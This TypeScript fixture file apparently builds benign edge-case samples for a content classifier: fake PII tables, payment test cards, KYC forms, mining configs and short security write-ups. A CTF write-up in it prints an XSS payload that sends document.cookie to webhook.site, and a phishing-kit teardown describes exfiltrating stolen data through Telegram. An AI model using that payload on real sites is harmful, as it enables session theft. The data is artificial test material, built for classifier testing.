// More benign artifacts close to the rules' edges: an independent reviewer's ten (which the first rules held), and
// regional finance, KYC, commerce, inventory, HR and CRM demos, payment-provider docs, security write-ups and mining
// and crypto tooling. Every number here is made up; none may hold.
import type { Sample } from "./benign.ts";

function luhnDigit(body: string): string {
  let sum = 0, double = true;
  for (let i = body.length - 1; i >= 0; i--) { let d = Number(body[i]); if (double) { d *= 2; if (d > 9) d -= 9; } sum += d; double = !double; }
  return String((10 - (sum % 10)) % 10);
}
const withLuhn = (body: string) => body + luhnDigit(body);
const html = (title: string, body: string, script = "") => `<html><head><title>${title}</title></head><body>${body}${script ? `<script>${script}</script>` : ""}</body></html>`;
const app = (id: string, title: string, text: string): Sample => ({ id: `benign-edge-${id}`, input: { kind: "app", format: "html", title, text } });
const doc = (id: string, title: string, text: string): Sample => ({ id: `benign-edge-${id}`, input: { kind: "doc", format: "pm", title, text } });

const imeis = ["35391108", "35328415", "35467012", "35917310", "35290611", "35660711"].map((tac, i) => withLuhn(tac + String(100000 + i * 7919).slice(0, 6)));

const REVIEWER: Sample[] = [
  app("imei-stock", "Stock", html("Phone Stock", `<h1>Phone Stock</h1><table><tr><th>Model</th><th>IMEI</th></tr>${imeis.map(n => `<tr><td>iPhone 15</td><td>${n}</td></tr>`).join("")}</table>`)),
  app("fd-rates", "Best FD rates 2026", html("Best Fixed Deposit Rates 2026", `<h1>Compare FD rates</h1><p>Fixed deposits give guaranteed returns and are a risk-free investment for savers.</p><p>Deposit from Rs 1,000. Compare HDFC, SBI and ICICI rates below.</p>`)),
  doc("cv-priya", "My CV", `# Priya Sharma\n\nDate of birth: 12 March 1998\nHome address: 42 Park Street, Kolkata\nPhone: +91 98301 23456\nEmail: priya.sharma98@gmail.com\n\n## Experience\nWorks at Infosys as a software engineer.`),
  app("m365-helpdesk", "Microsoft 365 support", html("Microsoft 365 Support for Small Business", `<h1>Microsoft 365 help desk</h1><p>Locked out? Account locked? Our technicians fix Microsoft 365, Outlook and Windows issues. Call now: (415) 555-0134. Tech support available 24/7.</p>`)),
  app("cryptojacking-blog", "What is cryptojacking", html("Cryptojacking explained", `<h1>Cryptojacking explained</h1><p>In 2017 sites embedded coinhive.min.js to mine Monero in visitors' browsers. Today attackers run XMRig against stratum+tcp:// pools.</p>`)),
  app("rig-dashboard", "My rig", html("Rig dashboard", `<h1>My mining rig</h1><p>Pool: stratum+tcp://xmr.pool.example.org:3333</p><p>Hashrate: 12.3 kH/s</p>`)),
  app("payroll-demo", "Payroll demo", html("Payroll demo", `<table><tr><th>Name</th><th>SSN</th></tr><tr><td>Ann</td><td>123-45-6789</td></tr><tr><td>Bob</td><td>234-56-7890</td></tr><tr><td>Cy</td><td>345-67-8901</td></tr></table>`)),
  doc("test-cards-doc", "Test cards", `# Test cards for our checkout\n\nRazorpay: 5267 3181 8797 5449\nAdyen Visa: 4166 6766 6766 6746\nAdyen MC: 5555 3412 4444 1115\nAdyen Amex: 3700 0000 0000 002\nBraintree: 4005 5192 0000 0004\nBraintree MC: 5431 1111 1111 1111\n`),
  app("acme-formspree-login", "Acme login", html("Acme - Sign in", `<h1>Sign in to Acme</h1><form action="https://formspree.io/f/abcd"><input type="email" name="email"><input type="password" name="pw"><button>Log in</button></form>`)),
  app("crypto-prices", "Crypto prices", html("Crypto prices", `<h1>Live crypto prices</h1><p>BTC, ETH, SOL prices from Binance and Coinbase. Airdrop tracker. Send ETH to 0x52908400098527886E0F7030069857D2E4169EE7 to tip.</p>`, `fetch("https://api.binance.com/api/v3/ticker/price").then(r=>r.json())`)),
];

const banks = ["HDFC Bank", "SBI", "ICICI Bank", "Axis Bank", "Kotak", "Bajaj Finance"];
const FINANCE: Sample[] = [
  ...banks.map((bank, i) => app(`fd-${i}`, `${bank} FD calculator`, html(`${bank} FD calculator`, `<h1>${bank} fixed deposit calculator</h1><p>Guaranteed returns of ${6 + i * 0.25}% per year. A risk-free investment backed by DICGC insurance up to Rs 5 lakh. Deposit from Rs 5,000 for 1 to 10 years.</p><label>Amount <input type="number" value="100000"></label><label>Tenure (years) <input type="number" value="3"></label><p id="out"></p>`,
    `document.querySelectorAll("input").forEach(i=>i.oninput=()=>{const [a,t]=[...document.querySelectorAll("input")].map(x=>+x.value);document.getElementById("out").textContent="Maturity: Rs "+Math.round(a*Math.pow(1+${(6 + i * 0.25) / 100},t))})`))),
  app("sip", "SIP calculator", html("SIP calculator", `<h1>Mutual fund SIP calculator</h1><p>Invest monthly. Returns are market-linked and not guaranteed. Past returns of 12% per year do not promise future returns.</p><input type="number" value="5000"><button>Calculate</button>`)),
  app("upi-pay", "Pay with UPI", html("Pay with UPI", `<h1>Pay ₹499 for Sprout Garden Pro</h1><p>Scan the QR with Google Pay, PhonePe or Paytm, or pay to UPI ID sproutgarden@okhdfcbank.</p><p>After paying, enter the 12-digit UTR number from your UPI app.</p><form id="u"><input name="utr" inputmode="numeric" maxlength="12"><button>Confirm payment</button></form>`, `document.getElementById("u").onsubmit=async e=>{e.preventDefault();await fetch("https://api.sproutgarden.co/upi/confirm",{method:"POST",body:new FormData(e.target)})}`)),
  app("kyc-upload", "Complete your KYC", html("Complete KYC · Nimbus Pay", `<h1>Complete your KYC for Nimbus Pay</h1><p>RBI rules ask us to verify your identity. Upload your PAN card and Aadhaar (masked).</p><label>PAN <input name="pan" placeholder="ABCDE1234F" maxlength="10"></label><label>Aadhaar (last 4 digits) <input name="aadhaar4" maxlength="4"></label><label>Date of birth <input type="date" name="dob"></label><label>Enter the OTP sent to your mobile <input name="otp" autocomplete="one-time-code" maxlength="6"></label><button>Verify</button>`, `document.querySelector("button").onclick=()=>fetch("https://api.nimbuspay.dev/kyc",{method:"POST"})`)),
  doc("aadhaar-pan-format", "Aadhaar and PAN formats", `# Aadhaar and PAN number formats\n\nAadhaar is 12 digits, shown as 1234 5678 9012; the last digit is a Verhoeff check digit. Always show it masked as XXXX XXXX 9012.\n\nPAN is 10 characters: five letters, four digits, one letter, for example ABCDE1234F. The fourth letter is the holder type: P for a person, C for a company.\n\nPassport numbers are a letter and 7 digits, for example passport number: K1234567.\n\nNever store full Aadhaar numbers; the law requires masking.`),
  doc("gold-loan", "Gold loan FAQ", `# Gold loan FAQ\n\nGet up to 75% of your gold's value. Interest from 0.79% per month. Guaranteed same-day disbursal. Deposit your gold at any branch; we return it when you repay.\n\nCall our helpline 1800-266-0101 (toll free).`),
  app("chit-fund", "Savings club tracker", html("Savings club", `<h1>Our savings club</h1><p>12 members deposit Rs 2,000 each month. Each month one member takes the pot. Guaranteed payout to every member over the year.</p><table><tr><th>Month</th><th>Taken by</th></tr><tr><td>Jan</td><td>Asha</td></tr><tr><td>Feb</td><td>Ravi</td></tr></table>`)),
];

const orderIds = Array.from({ length: 8 }, (_, i) => withLuhn(`4${String(203_118_400_000_000 + i * 91_337).slice(0, 14)}`));
const COMMERCE: Sample[] = [
  app("orders", "Orders", html("Orders", `<h1>Recent orders</h1><table><tr><th>Order ID</th><th>Customer</th><th>Total</th><th>Status</th></tr>${orderIds.map((id, i) => `<tr><td>${id}</td><td>Customer ${i + 1}</td><td>₹${(i + 3) * 411}</td><td>Shipped</td></tr>`).join("")}</table>`)),
  app("tracking", "Shipments", html("Shipments", `<h1>Shipment tracking</h1><ul>${orderIds.map(id => `<li>AWB tracking number ${id.slice(0, 13)}: in transit</li>`).join("")}</ul>`)),
  app("device-inventory", "IT device inventory", html("Device inventory", `<h1>Laptop and phone inventory</h1><table><tr><th>Device</th><th>Serial</th><th>IMEI</th><th>Assigned to</th></tr>${imeis.map((n, i) => `<tr><td>Pixel 8</td><td>SN-${80_000 + i}</td><td>${n}</td><td>employee ${i + 1}</td></tr>`).join("")}</table>`)),
  doc("imei-list", "Repair shop intake", `# Repair intake, week 49\n\n${imeis.map((n, i) => `- IMEI ${n}: screen replacement, customer ${i + 1}`).join("\n")}`),
  app("gift-codes", "Gift card codes (internal)", html("Gift codes", `<h1>Promo gift codes</h1><p>Internal list of promo code numbers for the December campaign.</p><ul>${orderIds.map(id => `<li>Code ${id}</li>`).join("")}</ul>`)),
  app("flipkart-clone", "Store demo", html("ShopNow demo", `<h1>ShopNow</h1><p>Free delivery on orders above ₹499. Pay by UPI, card or cash on delivery.</p><div class="product">Running shoes ₹1,299 <button>Add to cart</button></div><div class="product">Kurta ₹799 <button>Add to cart</button></div>`)),
];

const people = ["Aarav Mehta", "Diya Nair", "Kabir Singh", "Ananya Iyer", "Rohan Das", "Meera Pillai", "Vikram Rao", "Sara Khan", "Arjun Reddy", "Isha Gupta"];
const HR: Sample[] = [
  app("hr-demo-pii", "HR records demo", html("HR records (sample data)", `<h1>Employee records</h1><p>Sample data for the demo; every person here is made up.</p><table><tr><th>Name</th><th>DOB</th><th>PAN</th><th>Phone</th><th>Address</th></tr>${people.map((p, i) => `<tr><td>${p}</td><td>199${i}-0${(i % 9) + 1}-1${i}</td><td>ABCPK${1000 + i}L</td><td>+91 98${String(10_000_000 + i * 1311).slice(0, 8)}</td><td>${10 + i} MG Road, Bengaluru</td></tr>`).join("")}</table>`)),
  app("us-hr-demo", "Benefits enrollment demo", html("Benefits demo", `<h1>Benefits enrollment (mock data)</h1><table><tr><th>Employee</th><th>SSN</th><th>Plan</th></tr>${["Ann Lee", "Bo Chen", "Cal Diaz", "Dee Fox", "Eve Gray", "Fay Hill"].map((p, i) => `<tr><td>${p}</td><td>${["111-22-3333", "222-33-4444", "333-44-5555", "123-45-6789", "078-05-1120", "219-09-9999"][i]}</td><td>PPO</td></tr>`).join("")}</table>`)),
  app("crm-demo", "CRM demo", html("CRM demo", `<h1>Leads</h1><table>${people.map((p, i) => `<tr><td>${p}</td><td>${p.split(" ")[0]!.toLowerCase()}@${["gmail.com", "yahoo.co.in", "outlook.com", "rediffmail.com"][i % 4]}</td><td>+91 99${String(20_000_000 + i * 773).slice(0, 8)}</td><td>${["Hot", "Warm", "Cold"][i % 3]}</td></tr>`).join("")}</table>`)),
  doc("resume-us", "Resume", `# Jordan Miller\n\n1180 Oak Avenue, Austin, TX · (512) 555-0172 · jordan.miller@gmail.com · born 4 May 1994\n\n## Experience\n\n- Data analyst, Brightdesk (2021 to now)\n- Intern, Kitewave (2019)\n\n## Skills\n\nSQL, Python, Looker.`),
  doc("resume-in", "Resume", `# Rahul Verma\n\nDate of birth: 2 Feb 1996 · Address: Flat 12, Shanti Apartments, Pune 411001 · Mobile: +91 98220 45567 · rahul.verma@gmail.com\n\nWorks at TCS as a Java developer. Previously at Wipro.\n\nPassport number: M1234567 (for visa processing).`),
  doc("emergency-contacts", "Emergency contacts", `# Emergency contacts, Sunrise Apartments\n\n${people.slice(0, 8).map((p, i) => `- Flat ${101 + i}: ${p}, +91 98${String(40_000_000 + i * 977).slice(0, 8)}`).join("\n")}\n\nSecurity desk: 080 4110 2233.`),
];

const PROVIDER_DOCS: Sample[] = [
  doc("razorpay-test", "Razorpay test mode", `# Testing Razorpay\n\nUse test mode keys. Test cards: Visa 4111 1111 1111 1111, Mastercard 5267 3181 8797 5449, any future expiry such as 12/30, any CVV such as 123. Test UPI ID: success@razorpay. Netbanking: pick any bank and click Success.`),
  doc("stripe-test", "Stripe test cards", `# Stripe test cards\n\n- 4242 4242 4242 4242: succeeds\n- 4000 0025 0000 3155: needs 3D Secure\n- 4000 0000 0000 9995: declined, insufficient funds\n- 5555 5555 5555 4444: Mastercard\n- 3782 822463 10005: Amex\n\nUse any future expiry like 12/34 and any CVC.`),
  doc("payu-test", "PayU sandbox", `# PayU sandbox cards\n\nCard number 5123 4567 8901 2346, expiry 05/30, CVV 123, name on card Test User, OTP 123456. Debit card 4012 0010 3714 1112, expiry 05/30, CVV 123.`),
  doc("adyen-test", "Adyen test cards", `# Adyen test card numbers\n\nVisa 4111 1111 4555 1142 (03/30, CVC 737), Mastercard 5555 3412 4444 1115 (03/30, 737), Amex 3700 0000 0000 002 (03/30, 7373), Diners 3600 6666 3333 44 (03/30, 737), Discover 6011 6011 6011 6611 (03/30, 737), JCB 3569 9900 1009 5841 (03/30, 737).`),
  app("checkout-tester", "Checkout tester", html("Checkout tester", `<h1>Sandbox checkout tester</h1><p>Pick a test card:</p><select>${["4111 1111 1111 1111", "5267 3181 8797 5449", "4012 0010 3714 1112", "5123 4567 8901 2346", "3700 0000 0000 002", "6011 1111 1111 1117"].map(n => `<option>${n}</option>`).join("")}</select><label>Card number <input name="card"></label><label>Expiry <input name="exp" placeholder="MM/YY"></label><label>CVV <input name="cvv"></label><button>Pay (test mode)</button>`)),
];

const SECURITY: Sample[] = [
  doc("phishing-kit-analysis", "Phishing kit teardown", `# Teardown of a PayPal phishing kit\n\nThe kit copies the PayPal login page, asks for the password and then the card number, and sends each field to a Telegram bot through api.telegram.org/bot<token>/sendMessage. It looks up the victim's IP with ipinfo.io first. After the card step it redirects to https://www.paypal.com so the victim suspects nothing.\n\nIndicators: the lookalike host paypal-verify-account.example, the bot token pattern, and the geolocation call. We reported the bot to Telegram.`),
  doc("sim-swap", "SIM swap write-up", `# How SIM swap fraud works\n\nThe attacker calls the carrier pretending to be you, gets a new SIM, then receives your one-time codes. Defences: a carrier PIN, app-based 2FA instead of SMS, and never sharing an OTP. If your phone loses signal suddenly, call your carrier from another phone.`),
  doc("drainer-analysis", "Wallet drainer analysis", `# How wallet drainers work\n\nScam sites say "connect your wallet" to claim an airdrop, then ask you to sign a permit that lets them move your tokens. Some ask you to "restore your wallet" with your secret recovery phrase. Revoke approvals with revoke.cash. Never sign a message you do not understand.`),
  doc("malware-report", "Incident report: loader", `# Incident: obfuscated loader on a partner site\n\nThe page ran eval(atob(...)) on a long base64 string that pulled a second stage. Identifiers looked like _0x3f2a, typical of javascript-obfuscator. We blocked the domain and notified the partner.`),
  doc("ctf-writeup", "CTF writeup", `# CTF writeup: web 200\n\nThe app reflected input into a script tag. Payload: </script><script>fetch('https://webhook.site/our-id?c='+document.cookie)</script>. We used webhook.site to receive the cookie and got the flag.`),
  doc("threat-model", "Threat model", `# Threat model for the checkout\n\nAttacker goals: steal card numbers, take over accounts, deface the store. Threat: an attacker could say "we will take down your site tomorrow" in an extortion email; we route those to legal. Mitigations: WAF, rate limits, 2FA for admins.`),
];

const MINING: Sample[] = [
  doc("xmrig-config", "XMRig setup notes", `# XMRig on my home server\n\nconfig.json: "url": "stratum+tcp://pool.supportxmr.com:3333", "user": "<my wallet>", "threads": 4. Hashrate about 2.1 kH/s on a Ryzen 5. Electricity costs more than it earns; it is a learning project.`),
  app("hashrate-calc", "Mining profitability calculator", html("Mining calculator", `<h1>Is mining worth it?</h1><label>Hash rate (MH/s) <input type="number" value="100"></label><label>Power (W) <input type="number" value="300"></label><label>Electricity (per kWh) <input type="number" value="0.12"></label><p id="r"></p>`, `document.querySelectorAll("input").forEach(i=>i.oninput=()=>{const [h,w,c]=[...document.querySelectorAll("input")].map(x=>+x.value);document.getElementById("r").textContent="Daily power cost: $"+(w*24/1000*c).toFixed(2)})`)),
  app("pool-stats", "Pool stats", html("Pool stats", `<h1>Pool stats</h1><p>Connect your miner to stratum+tcp://eu.pool.example.org:4444. Current pool hash rate 1.2 GH/s, 830 miners. Payout threshold 0.1 XMR.</p>`)),
  doc("coinhive-history", "CoinHive history", `# What happened to CoinHive\n\nCoinHive offered a JavaScript miner (coinhive.min.js, new CoinHive.Anonymous('SITE_KEY')) that sites could embed instead of ads. Most use was without consent, browsers and antivirus blocked it, and it shut down in March 2019.`),
  app("wallet-gen", "Address checker", html("Address checker", `<h1>Check an Ethereum address</h1><input id="a" placeholder="0x..."><button id="b">Check</button><p id="o"></p>`, `document.getElementById("b").onclick=()=>{const a=document.getElementById("a").value;document.getElementById("o").textContent=/^0x[0-9a-fA-F]{40}$/.test(a)?"Valid":"Invalid"}`)),
  app("airdrop-tracker", "Airdrop tracker", html("Airdrop tracker", `<h1>Upcoming airdrops</h1><p>We list announced token airdrops from official project blogs. We never ask you to send crypto: a real airdrop never needs a deposit, so any "send 0.1 ETH to receive 1 ETH" offer is a scam.</p><ul><li>Project A: snapshot 20 Dec</li><li>Project B: claim opens Jan</li></ul>`)),
  app("defi-yield", "Yield dashboard", html("Yield dashboard", `<h1>Stablecoin yields</h1><p>Variable APY, not guaranteed. Aave USDC 4.1%, Compound 3.8%. Deposit through the protocols' own apps.</p><table><tr><td>Aave</td><td>4.1%</td></tr></table>`)),
];

export function regionalSamples(): Sample[] {
  return [...REVIEWER, ...FINANCE, ...COMMERCE, ...HR, ...PROVIDER_DOCS, ...SECURITY, ...MINING];
}
